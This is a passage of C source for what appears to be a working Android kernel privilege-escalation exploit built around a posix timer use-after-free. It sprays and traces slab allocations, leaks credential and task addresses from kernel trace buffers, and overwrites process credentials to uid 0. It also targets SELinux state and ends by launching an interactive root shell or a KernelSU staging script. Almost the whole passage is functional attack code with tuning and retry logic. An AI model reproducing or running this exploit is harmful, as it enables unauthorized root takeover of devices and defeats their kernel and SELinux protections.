                            i ? "," : "", atomic_load(&g_spray_tids[i]));
        logf("[tax] spray tids %s\n", tids);
    }
    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ev(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
                break;
            }
            if (!free_seen && scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m <= 0)
            continue;
        if (scan_page_alloc_ev(raw, (size_t)m, slab_pfn))
            hit = 1;
        else if (!free_seen && scan_page_free(raw, (size_t)m, slab_pfn))
            free_seen = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d foreign=%d after %ldms\n",
         tag, free_seen, hit, g_tax.foreign_pid, now_ms() - t1);
    logf("[trace] cumulative cpus %d/%d: dropped=%ld/%ld overrun=%ld/%ld\n",
         g_cpus.victim, g_cpus.log,
         trace_stat(g_cpus.victim, "dropped events"),
         trace_stat(g_cpus.log, "dropped events"),
         trace_stat(g_cpus.victim, "overrun"),
         trace_stat(g_cpus.log, "overrun"));
    if (g_tax.hit)
        logf("[tax] HIT frag: pfn=%#llx pid=%d gfp=%#llx\n",
             slab_pfn, g_tax.hit_pid, g_tax.hit_gfp);
    if (g_tax.slab_pid)
        logf("[tax] H2 slab-page: pfn=%#llx pid=%d gfp=%#llx (no payload)\n",
             slab_pfn, g_tax.slab_pid, g_tax.slab_gfp);
    if (g_tax.foreign_pid)
        logf("[tax] B foreign: pfn=%#llx pid=%d gfp=%#llx\n",
             slab_pfn, g_tax.foreign_pid, g_tax.foreign_gfp);
    if (g_tax.split_pid)
        logf("[tax] S split: pfn=%#llx pid=%d spray=%d gfp=%#llx half=%d "
             "node_half=%d\n",
             g_tax.split_pfn, g_tax.split_pid, is_spray_tid(g_tax.split_pid),
             g_tax.split_gfp, g_tax.split_half, (int)((V >> 12) & 1));
    if (g_tax.block_pid)
        logf("[tax] L block: pfn=%#llx pid=%d order=%u block_pfn=%#llx\n",
             slab_pfn, g_tax.block_pid, g_tax.block_order, g_tax.block_pfn);
    if (!hit)
    {
        /* Classify for the record; the reap stays gated on the frag hit, so
         * the fatal case is never reaped.  A burst miss is retryable: the
         * zombie is held and the stage draws a new victim (the original
         * PoC's behaviour, not the taxonomy build's end-the-attempt). */
        if (!free_seen)
            logf("[tax] A unseen: pfn=%#llx free record not observed "
                 "(free_id=%u) and no allocation observed (slab_own=%d/%d)\n",
                 slab_pfn, g_t_page_free, slab_own,
                 (int)(0x2000 / TIMER_ALLOC));
        else if (!g_tax.slab_pid && !g_tax.foreign_pid && !g_tax.split_pid &&
                 !g_tax.block_pid)
            logf("[tax] B free: pfn=%#llx freed, not reallocated\n", slab_pfn);
        g_held++;
        res->retry = 1;
        res->outcome = TIMER_PLANT_RETRY_OTHER;
        if (getenv("TIMER_REAP_FREE") && free_seen && !g_tax.slab_pid &&
            !g_tax.foreign_pid && !g_tax.split_pid && !g_tax.block_pid)
        {
            /* ROOTED TEST: deliberately reap a B-free page.  The node still
             * holds its original k_itimer bytes, so this is the cheapest way
             * to learn whether the erase on an untouched stale node is benign.
             * Run only with panic_on_oops=0. */
            int st = 0;

            logf("[tax] B-free reap: waitpid now\n");
            if (waitpid(T, &st, 0) == T)
                logf("[tax] B-free reap returned status=%#x\n", st);
            else
                logf("[tax] B-free reap waitpid errno=%d\n", errno);
            res->ok = 1;
            res->outcome = TIMER_PLANT_OK;
            free(payload);
            return;
        }
        free(payload);
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        return;
    }

    usleep(1000);
    if (getenv("TIMER_TRACE_KEEP"))
        wr(TR "/tracing_on", "1"); /* diagnostic: record the reap's probes */
    int st = 0;
    waitpid(T, &st, 0);
    if (getenv("TIMER_TRACE_KEEP"))
        wr(TR "/tracing_on", "0"); /* freeze the reap's probe records */
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    log_plant_stage(tag, "reap");
    {
        /* Backstop for a zombie whose stamps were incomplete at the early
         * check.  The reap has already run here; a hold-short plant is safe
         * to reject because the lock was free at the read, the exec
         * succeeded and the timers are already dequeued. */
        struct timer_timing t = plant_timing();

        if (t.hold_short)
        {
            log_timing_miss(tag, &t);
            res->timing_miss = 1;
            res->timing = t;
            res->reaped = 1;
            res->retry = 1;
            res->outcome = TIMER_PLANT_EXEC_SUCCEEDED_KILLED;
            res->arm = g_arm_mode;
            if (g_stage_page)
            {
                res->d_phase = atomic_load(&g_stage_page->d_phase);
                res->kill_reason = atomic_load(&g_stage_page->kill_reason);
            }
            logf("[-] plant%d timing hold-short (reap backstop); retryable\n",
                 tag);
            free(payload);
            return;
        }
    }
    res->reaped = 1;
    res->A = V + g_timer_node_off;
    res->ok = 1;
    res->outcome = TIMER_PLANT_OK;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : (mode == 3 ? "ptr" : "zero"), target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, tc = 0;
        struct child_hello hello;
        int hello_ok = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        int wfd = -1;
        volatile unsigned *wake = NULL;

        if (g_spin_wake)
        {
            wfd = wake_create();
            if (wfd >= 0)
            {
                void *wp = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                MAP_SHARED, wfd, 0);

                if (wp == MAP_FAILED)
                {
                    close(wfd);
                    wfd = -1;
                }
                else
                {
                    memset(wp, 0, 4096);
                    wake = wp;
                    wake[WAKE_CPU] = (unsigned)wake_cpu();
                }
            }
            if (!wake)
                logf("[wake] spin page unavailable; pipe wake\n");
        }
        trace_start();
        if (plan_leak_cpus() < 0)
            logf("[-] leak: layout lost\n");
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            child_restore_signals();
            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            {
                int leak_list[CPU_ALLOC_MAX_CPUS];
                int n_leak = mask_list(
                    pinning_mask(&g_layout, pinning_find(&g_layout, "leak")),
                    leak_list, CPU_ALLOC_MAX_CPUS);
                int lc = pin_mask(leak_list, n_leak, "leak child");

                if (lc < 0)
                {
                    struct child_hello bad = {CHILD_HELLO, -1, 0};

                    (void)write(4, &bad, sizeof(bad));
                    _exit(125);
                }
            }
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *av[9];
                char warg[16] = "";
                int n = 0;
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                av[n++] = (char *)"/proc/self/exe";
                if (g_profile_path)
                {
                    av[n++] = (char *)"--profile";
                    av[n++] = (char *)g_profile_path;
                }
                av[n++] = (char *)"wait";
                av[n++] = (char *)cmode;
                if (wfd >= 0)
                {
                    snprintf(warg, sizeof warg, "%d", wfd);
                    av[n++] = warg;
                }
                av[n] = NULL;
                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            if (wake)
                munmap((void *)wake, 4096);
            if (wfd >= 0)
                close(wfd);
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        /*
         * The child reports the CPU its exec ran on before it re-pins to the
         * wake CPU.  Read *that* CPU's buffer (the exec cred allocation), not
         * the planned victim: the allocator's mask may have landed elsewhere.
         * The parent's own fork/task allocation is on the logger's actual CPU.
         */
        memset(&hello, 0, sizeof(hello));
        {
            struct pollfd hf = {.fd = st[0], .events = POLLIN};

            if (poll(&hf, 1, 1000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello.magic == CHILD_HELLO)
                hello_ok = 1;
        }
        if (hello_ok && !hello.ok)
            layout_fail("[-] layout: the leak child could not take any "
                        "leak-mask cpu\n");
        {
            int pcpu = sched_getcpu();
            int ccpu = hello_ok ? hello.cpu : g_cpus.victim;

            n = read_cpu(pcpu, raw,
                         (ccpu != pcpu ? 24u : 48u) << 20);
            if (ccpu != pcpu)
            {
                size_t off = n > 0 ? (size_t)n : 0;
                long n2 = read_cpu(ccpu, raw + off, (48u << 20) - off);

                if (n2 > 0)
                    n += n2;
            }
        }
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
            if (getenv("TIMER_DIAG_TASK"))
                diag_task_scan(raw, (size_t)n, getpid());
        }
        if (R && (!g_fake_stage || task) && hello_ok)
        {
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d ecpu=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc,
                     hello.cpu);
                if (wake)
                {
                    int ready = 0;

                    for (int i = 0; i < 2000 && !ready; i++)
                    {
                        if (__atomic_load_n(&wake[WAKE_READY], __ATOMIC_ACQUIRE))
                            ready = 1;
                        else
                            usleep(1000);
                    }
                    if (ready)
                        logf("[wake] child spinning on cpu=%u\n", wake[WAKE_CPU]);
                    else
                        logf("[wake] child did not report ready; pipe wake\n");
                }
                g_wake_page = wake;
                g_wake_fd = wfd;
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%d ecpu=%d recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello_ok, hello.cpu, c, task, tc);
        if (wake)
            munmap((void *)wake, 4096);
        if (wfd >= 0)
            close(wfd);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode, int wake_fd, int start_cpu)
{
    struct child_report rep;
    char ch;
    struct child_hello hello;
    int exec_cpu = start_cpu;
    volatile unsigned *wake = NULL;

    /* The leak child was pinned to the victim CPU for the exec's cred
     * allocation; with the spin wake it is re-pinned off the trigger's CPUs
     * and waits in user space.  Both are settled before the hello. */
    if (wake_fd >= 0)
    {
        void *wp = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED,
                        wake_fd, 0);

        if (wp == MAP_FAILED)
            logf("[wake] child mmap failed (%s); pipe wake\n", strerror(errno));
        else
        {
            wake = wp;
            unsigned cpu = __atomic_load_n(&wake[WAKE_CPU], __ATOMIC_ACQUIRE);
            if (cpu < CPU_SETSIZE)
            {
                cpu_set_t set;

                CPU_ZERO(&set);
                CPU_SET((int)cpu, &set);
                (void)sched_setaffinity(0, sizeof set, &set);
            }
        }
    }
    /* The affinity was set before execve (the leak mask in leak_cred) and
     * execve preserves it; this process never derives the layout.  The exec
     * CPU is sampled at entry, before the wake re-pin below. */
    hello.magic = CHILD_HELLO;
    hello.cpu = exec_cpu;
    hello.ok = 1;
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (wake)
    {
        int got = 0;

        __atomic_store_n(&wake[WAKE_READY], 1u, __ATOMIC_RELEASE);
        for (unsigned long long spin = 0; spin < (1ULL << 36); spin++)
        {
            if (__atomic_load_n(&wake[WAKE_GO], __ATOMIC_ACQUIRE))
            {
                got = 1;
                break;
            }
            __asm__ volatile("" ::: "memory");
        }
        if (!got)
            _exit(133);
    }
    else if (read(3, &ch, 1) != 1)
        _exit(131);
    /*
     * The fake path verifies the parent's
     * uid repair before it commits to the worker.  The repair is an
     * unverified plant and a coin flip on 6.6; the child reports after each
     * attempt and blocks for another, so the parent replants only when the
     * uid is still dirty.  This report is the one readback the plant cannot
     * give, and it is the retry decision.
     *
     * A dirty uid cannot run the stage: with euid=0 and the dirtied uid the
     * worker execs but loses the credential's authority (every write denied,
     * sgpatch rc=1), and the child cannot repair itself (setresuid puts the
     * fake page -> __put_cred frees it -> panic, measured 2026-11-29).
     */
    if (!strcmp(mode, "fake"))
    {
        int round = 0;

        for (;;)
        {
            memset(&rep, 0, sizeof(rep));
            rep.magic = CHILD_MAGIC;
            rep.uid = (int)syscall(SYS_getuid);
            rep.euid = (int)syscall(SYS_geteuid);
            logf("[child] verify round=%d uid=%d euid=%d\n", round, rep.uid,
                 rep.euid);
            if (write(4, &rep, sizeof(rep)) != (ssize_t)sizeof(rep))
                _exit(132);
            if (rep.uid == 0)
                break;
            if (round + 1 >= UID_VERIFY_ROUNDS)
                break;
            /* The next byte is the parent's replant, or EOF when it gave up. */
            if (read(3, &ch, 1) != 1)
                _exit(131);
            round++;
        }
        close(3);
        if (rep.uid != 0)
        {
            logf("[-] child uid is not 0 after %d round(s): cred write did "
                 "not land\n", round + 1);
            _exit(3);
        }
        close(4);
        {
            char *const envp[] = {
                (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
                (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
                (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
                NULL};
            int st = 0;
            pid_t w;

            logf("[fake] child uid=%d euid=%d; forking worker\n",
                 rep.uid, rep.euid);
            w = fork();
            if (w == 0)
            {
                char *const av[] = {(char *)"sh",
                                    (char *)"/data/local/tmp/ksu_stage.sh",
                                    NULL};

                execve("/system/bin/sh", av, envp);
                _exit(127);
            }
            if (w > 0)
                waitpid(w, &st, 0);
            {
                /*
                 * The stage's own post-restore lines are SELinux-denied on
                 * this path (the fake-cred SID is checked as u:r:kernel:s0),
                 * so this process's report is carried in its exit code,
                 * which no LSM check can deny:
                 *   bit 7  the fd-1 probe write failed (the stage's stdout
                 *          after the restore was denied)
                 *   bit 6  the worker was killed; low 5 bits = its signal
                 *   else   the low 6 bits = the worker's exit code
                 * The parent (shell domain) decodes and logs it.
                 */
                ssize_t p;
                int perr = 0;
                int wsig = WIFSIGNALED(st) ? (WTERMSIG(st) & 0x1f) : 0;
                int wcode = WIFEXITED(st) ? (WEXITSTATUS(st) & 0x3f) : 0;

                errno = 0;
                p = write(1, "\n", 1);
                if (p != 1)
                    perr = errno;
                logf("[fake] worker exit=%#x fd1=%zd errno=%d\n", st, p,
                     perr);
                _exit((perr ? 0x80 : 0) | (wsig ? 0x40 | wsig : wcode));
            }
        }
    }
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}


/*
 * `timer probe` — the runtime half of the profile loop.  Prints the facts a
 * profile is checked against, in the `--runtime-facts` grammar, on stdout;
 * notes go to stderr so `timer probe > facts.txt` is a clean input file.
 * Uses TIMER_ORIGIN (qemu|device) for the origin, default device.
 */
static void probe_note(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    fputs("# ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

static void probe_slab(void)
{
    static const char *const caches[] = {
        "posix_timers_cache", "cred_jar", "task_struct",
    };
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512];
    unsigned seen = 0;

    if (!f)
    {
        probe_note("/proc/slabinfo unreadable: %s", strerror(errno));
        return;
    }
    while (fgets(line, sizeof(line), f))
    {
        char name[64];
        unsigned long active, total, objsize, objperslab, pagesperslab;
        size_t i;

        if (sscanf(line, "%63s %lu %lu %lu %lu %lu", name, &active, &total,
                   &objsize, &objperslab, &pagesperslab) != 6)
            continue;
        for (i = 0; i < sizeof(caches) / sizeof(caches[0]); i++)
        {
            if (strcmp(name, caches[i]))
                continue;
            printf("slab.%s.objsize = %lu\n", name, objsize);
            printf("slab.%s.objects = %lu\n", name, total);
            printf("slab.%s.objperslab = %lu\n", name, objperslab);
            printf("slab.%s.pagesperslab = %lu\n", name, pagesperslab);
            seen++;
        }
    }
    fclose(f);
    if (seen < 3)
        probe_note("/proc/slabinfo lacks %u of the three caches", 3 - seen);
}

#ifdef TIMER_NO_ZLIB
static void probe_config(void)
{
    probe_note("/proc/config.gz: built without zlib (TIMER_NO_ZLIB)");
}
#else
static void probe_config(void)
{
    static const char *const wanted[] = {
        "CONFIG_POSIX_TIMERS", "CONFIG_TRACEPOINTS", "CONFIG_FTRACE",
        "CONFIG_TRACING",      "CONFIG_SLUB",        "CONFIG_KALLSYMS",
        "CONFIG_DEBUG_INFO_BTF", "CONFIG_SECURITY_SELINUX", "CONFIG_HZ",
    };
    gzFile gz = gzopen("/proc/config.gz", "rb");
    char line[512];
    unsigned seen = 0;

    if (!gz)
    {
        probe_note("/proc/config.gz unreadable: %s", strerror(errno));
        return;
    }
    while (gzgets(gz, line, sizeof(line)))
    {
        size_t i;

        for (i = 0; i < sizeof(wanted) / sizeof(wanted[0]); i++)
        {
            size_t len = strlen(wanted[i]);

            if (!strncmp(line, wanted[i], len) && line[len] == '=')
            {
                char *value = line + len + 1;

                value[strcspn(value, "\r\n")] = 0;
                printf("config.%s = %s\n", wanted[i], value);
                seen++;
            }
            else if (!strncmp(line, "# ", 2) &&
                     !strncmp(line + 2, wanted[i], len) &&
                     !strncmp(line + 2 + len, " is not set", 11))
            {
                printf("config.%s = n\n", wanted[i]);
                seen++;
            }
        }
    }
    gzclose(gz);
    probe_note("/proc/config.gz read, %u symbols emitted", seen);
}
#endif

static void probe_trace(void)
{
    int dir = access(TR, R_OK | X_OK);
    int trig = access(TR "/events/kmem/rss_stat/trigger", W_OK);
    int raw = access(TR "/per_cpu/cpu0/trace_pipe_raw", R_OK);

    probe_note("tracefs: dir=%s trigger_write=%s raw_read=%s",
               dir == 0 ? "ok" : "missing", trig == 0 ? "ok" : "denied",
               raw == 0 ? "ok" : "denied");
}

static int probe_main(const char *profile_path)
{
    struct utsname u;
    const char *origin = getenv("TIMER_ORIGIN");

    if (uname(&u))
    {
        fprintf(stderr, "[-] uname failed: %s\n", strerror(errno));
        return 1;
    }
    printf("uname = %s\n", u.release);
    printf("origin = %s\n", origin && *origin ? origin : "device");
    probe_slab();
    probe_config();
    probe_trace();
    if (profile_path)
    {
        struct timer_profile profile;
        char err[256];

        if (timer_profile_load(profile_path, &profile, err, sizeof(err)))
        {
            fprintf(stderr, "[-] %s\n", err);
            return 1;
        }
        if (strcmp(profile.release, u.release))
        {
            fprintf(stderr, "[-] profile release %s does not match %s\n",
                    profile.release, u.release);
            return 1;
        }
        probe_note("profile matches the running kernel (%s)", profile.release);
    }
    fflush(stdout);
    return 0;
}

/* A lab marker file, looked up beside the run (GHOSTLOCK_HOME), on the shared
 * storage and in the shell-writable temp dir.  Readable by the app uid in the
 * home and by the shell uid on the Shizuku path, so either launch route can
 * enable a diagnostic with one pushed file. */
static int main_marker(const char *name, char *out, size_t n)
{
    static const char *const dirs[] = { NULL, "/sdcard", "/data/local/tmp" };
    const char *home = getenv("GHOSTLOCK_HOME");

    for (size_t i = 0; i < sizeof dirs / sizeof dirs[0]; i++)
    {
        const char *d = i ? dirs[i] : home;

        if (!d)
            continue;
        snprintf(out, n, "%s/%s", d, name);
        if (access(out, R_OK) == 0)
            return 1;
    }
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    char release[128] = {0};
    struct timer_profile profile;
    int have_profile = 0;
    int argi = 1;
    const char *profile_path = NULL;
    const char *tuning_path = NULL;
    const char *vr_tag_clear = NULL;
    int verdict_stderr = 0;
    const char *mode;
    /* The CPU this process started on: for the leak child this is the CPU
     * the execve (and its cred allocation) ran on, sampled before any
     * startup work (marker probes, the profile parse) can migrate the task.
     * The parent reads exactly this CPU's trace buffer. */
    const int start_cpu = sched_getcpu();

    setvbuf(stdout, NULL, _IONBF, 0);
    /* A broken pipe (the arm timeout path, a closed spray socket) must not
     * kill a helper thread. */
    signal(SIGPIPE, SIG_IGN);
    /* Lab markers: the observer histogram can be enabled without an app-side
     * contract.  A marker file in the run's home, /sdcard or /data/local/tmp
     * sets the diagnostic environment before any plant.  The timer runs as the
     * shell uid on the Shizuku path, so an `adb push` to /sdcard is enough for
     * a user series; on a rooted rig the same file can go in the home or
     * /data/local/tmp.  See
     * docs/analysis/timer-arm-observer-histogram-rationale.md. */
    {
        char mp[272];

        if (!getenv("TIMER_OBS_HIST") &&
            main_marker("timer.obs_hist", mp, sizeof mp))
            setenv("TIMER_OBS_HIST", "1", 1);
        if (!getenv("TIMER_OBS_SPIN") &&
            main_marker("timer.obs_spin", mp, sizeof mp))
            setenv("TIMER_OBS_SPIN", "1", 1);
        /* Forced no-'D' (the h1 escalation test) and a forced initial h1 arm
         * (the A/B): the same one-file delivery as the histogram markers. */
        if (!getenv("TIMER_OBS_NO_D") &&
            main_marker("timer.obs_no_d", mp, sizeof mp))
            setenv("TIMER_OBS_NO_D", "1", 1);
        if (!getenv("TIMER_OBS_POST") &&
            main_marker("timer.obs_post", mp, sizeof mp))
            setenv("TIMER_OBS_POST", "1", 1);
        if (!getenv("TIMER_ARM") &&
            main_marker("timer.arm_d", mp, sizeof mp))
            setenv("TIMER_ARM", "d", 1);
        if (!getenv("TIMER_ARM") &&
            main_marker("timer.arm_h1", mp, sizeof mp))
            setenv("TIMER_ARM", "h1", 1);
    }

    while (argi < argc)
    {
        if (!strcmp(argv[argi], "--profile") && argi + 1 < argc)
        {
            profile_path = argv[argi + 1];
            argi += 2;
            continue;
        }
        if (!strncmp(argv[argi], "--profile=", 10))
        {
            profile_path = argv[argi] + 10;
            argi++;
            continue;
        }
        if (!strcmp(argv[argi], "--tuning") && argi + 1 < argc)
        {
            tuning_path = argv[argi + 1];
            argi += 2;
            continue;
        }
        if (!strncmp(argv[argi], "--tuning=", 9))
        {
            tuning_path = argv[argi] + 9;
            argi++;
            continue;
        }
        if (!strcmp(argv[argi], "--handoff-targets") && argi + 1 < argc)
        {
            g_handoff_targets_path = argv[argi + 1];
            argi += 2;
            continue;
        }
        if (!strcmp(argv[argi], "--vr-tag-clear") && argi + 1 < argc)
        {
            vr_tag_clear = argv[argi + 1];
            argi += 2;
            continue;
        }
        if (!strncmp(argv[argi], "--vr-tag-clear=", 15))
        {
            vr_tag_clear = argv[argi] + 15;
            argi++;
            continue;
        }
        if (!strcmp(argv[argi], "--verdict-stderr"))
        {
            verdict_stderr = 1;
            argi++;
            continue;
        }
        break;
    }
    /* One preference feeds both binaries: the app passes the flag, a CLI run
     * can use the same environment variable the native reads. */
    if (!vr_tag_clear)
        vr_tag_clear = getenv("GHOSTLOCK_VRKO_TAG_CLEAR");
    g_vrko_mode = vrko_mode_parse(vr_tag_clear);
    mode = argi < argc ? argv[argi] : "";
    g_verdict_stderr = verdict_stderr;
    /* This process becomes the parked holder after a hit; protect its
     * lifetime before anything is planted (a startup-time action, outside
     * the copy/walk window).  `wait` is this binary re-exec'd as the leak
     * child (it execs /proc/self/exe ... wait): it is not the holder, and it
     * must keep the default signal dispositions for the handoff worker. */
    if (strcmp(mode, "wait"))
        holder_protect();
    {
        const char *sw = getenv("TIMER_SPIN_WAKE");

        if (sw)
            g_spin_wake = atoi(sw) != 0;
    }

    if (!strcmp(mode, "probe"))
        return probe_main(profile_path);

    if (profile_path)
    {
        char err[256];
        struct utsname u;

        g_profile_path = profile_path;
        if (timer_profile_load(profile_path, &profile, err, sizeof(err)))
        {
            fprintf(stderr, "[-] %s\n", err);
            return 1;
        }
        if (uname(&u))
        {
            fprintf(stderr, "[-] uname failed: %s\n", strerror(errno));
            return 1;
        }
        if (strcmp(u.release, profile.release))
        {
            fprintf(stderr,
                    "[-] profile release %s does not match the running kernel %s\n",
                    profile.release, u.release);
            return 1;
        }
        snprintf(release, sizeof(release), "%s", profile.release);
        g_kbuild = &profile.kb;
        g_trigger = profile.trigger ? profile.trigger : TRIGGER_KILLABLE;
        logf("[+] trigger %s\n",
             g_trigger == TRIGGER_CORE_STATE ? "core_state" : "killable");
        have_profile = 1;
        if (profile.has_cred)
            g_cred = profile.cred;
        if (profile.timer_node_off)
            g_timer_node_off = profile.timer_node_off;
        if (profile.has_trace)
        {
            g_page_gfp_off = profile.trace.page_gfp_offset;
            g_page_gfp_size = profile.trace.page_gfp_size;
        }
        logf("[+] trace layout gfp@%#x/%u, node@%#x\n", g_page_gfp_off,
             g_page_gfp_size, g_timer_node_off);
        logf("[+] profile %s (fake constants %s)\n", profile_path,
             profile.has_fake ? "present" : "absent");
        if (profile.has_cred)
            logf("[+] cred layout: security@%u sid@%u blob@%u\n",
                 g_cred.security_offset, g_cred.sid_offset,
                 g_cred.security_blob);
        g_selinux_enforcing_off = profile.selinux_enforcing_off;
        g_selinux_initialized_off = profile.selinux_initialized_off;
        g_sig_enforce = profile.sig_enforce;
    }
    else
    {
        g_kbuild = kbuild_current(release, sizeof(release));
        if (!g_kbuild)
        {
            logf("[-] unsupported kernel: %s\n",
                 release[0] ? release : "(uname failed)");
            logf("[-] known builds:\n");
            kbuild_print_supported(stdout);
            return 1;
        }
        {
            unsigned maj = 0, min = 0;

            if (sscanf(release, "%u.%u", &maj, &min) == 2)
            {
                g_selinux_enforcing_off = (maj == 5 && min == 4) ? 1U : 0U;
                g_selinux_initialized_off =
                    (maj > 6 || (maj == 6 && min >= 6)) ? 1U : 2U;
            }
        }
    }
    if (!strcmp(mode, "build"))
    {
        logf("[+] running kernel: %s\n", release);
        kbuild_dump(g_kbuild, stdout);
        return 0;
    }
    logf("[+] build %s\n", release);
    logf("[+] selinux write: pointer at selinux_state (enforce@%u init@%u)\n",
         g_selinux_enforcing_off, g_selinux_initialized_off);
    if (tuning_path)
        tuning_load(tuning_path);

    if (!strcmp(mode, "wait"))
        return wait_child_main(argi + 1 < argc ? argv[argi + 1] : "verify",
                               argi + 2 < argc ? atoi(argv[argi + 2]) : -1,
                               start_cpu);

    if (!strcmp(mode, "shell"))
        shell_mode = 1;
    if (!strcmp(mode, "leak"))
        leak_only = 1;
    if (!strcmp(mode, "ids"))
        ids_only = 1;
    if (!strcmp(mode, "fake"))
        g_fake_stage = 1;

    if (have_profile)
    {
        if (g_fake_stage && !profile.has_fake)
        {
            logf("[-] the profile carries no fake constants; refusing fake\n");
            return 1;
        }
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (!strcmp(mode, "cpu") && argi + 1 < argc)
        g_victim_pref = atoi(argv[argi + 1]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    if (derive_cpus() != 0)
    {
